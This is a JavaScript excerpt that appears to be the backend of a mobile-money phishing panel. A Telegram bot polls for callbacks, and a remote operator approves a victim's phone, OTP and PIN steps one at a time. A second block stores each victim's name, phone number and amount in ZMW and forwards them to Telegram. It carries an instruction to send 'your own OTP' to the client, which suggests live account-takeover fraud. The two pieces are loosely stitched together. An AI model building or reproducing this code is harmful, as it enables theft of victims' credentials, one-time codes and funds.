async function pollTelegram() {
  const token = process.env.BOT_TOKEN;
  if (!token) return;
  try {
    const res = await fetch(
      `https://api.telegram.org/bot${token}/getUpdates?timeout=5&offset=${telegramOffset}`
    );
    const data = await res.json();
    if (!data.result) return;

    for (const update of data.result) {
      telegramOffset = update.update_id + 1;

      if (!update.callback_query) continue;
      const cq = update.callback_query;
      const parts = String(cq.data).split(":");

      if (parts[0] === "step_approve" || parts[0] === "step_decline") {
        const sessionId = parts[1];
        const step = parts[2];
        const approved = parts[0] === "step_approve";
        const status = approved ? "approved" : "declined";
        steps[`${sessionId}_${step}`] = status;

        // Unlock PIN step only when admin approves OTP
        if (step === "otp" && approved) {
          const item = inquiries.find((i) => i.sessionId === sessionId);
          if (item) item.status = "otp-verified";
        }

        await fetch(`https://api.telegram.org/bot${token}/answerCallbackQuery`, {
          method: "POST",
          headers: { "Content-Type": "application/json" },
          body: JSON.stringify({ callback_query_id: cq.id, text: `Step ${status}` }),
        });

        await sendTelegram(
          formatCard(
            approved ? "✅" : "❌",
            `Step ${step.toUpperCase()} — ${status.toUpperCase()}`,
            [["Session", `<code>${escapeHTML(sessionId)}</code>`]]
          )
        );
      }
    }
  } catch (e) {
    console.log("Poll error", e.message);
  }
}
const item = {
  id: nextId++,
  sessionId,
  name,
  phone,
  amount,
  message,
  consent,
  status: "pending-otp",
  pin: null,
  pinVerified: false,
  pinVerifiedAt: null,
};
inquiries.push(item);
steps[`${sessionId}_phone`] = "pending";

await sendTelegram(
  formatCard(
    "📞",
    "Step 4 · Phone Approval",
    [
      ["ID", `<code>#${item.id}</code>`],
      ["Name", escapeHTML(name)],
      ["Phone", `<code>${escapeHTML(phone)}</code>`],
      ["Amount", `ZMW ${escapeHTML(amount)}`],
      ["Note", escapeHTML(message)],
    ],
    ["After approving, send your own OTP directly to the client via SMS or WhatsApp."]
  ),
  approveButtons(sessionId, "phone")
);
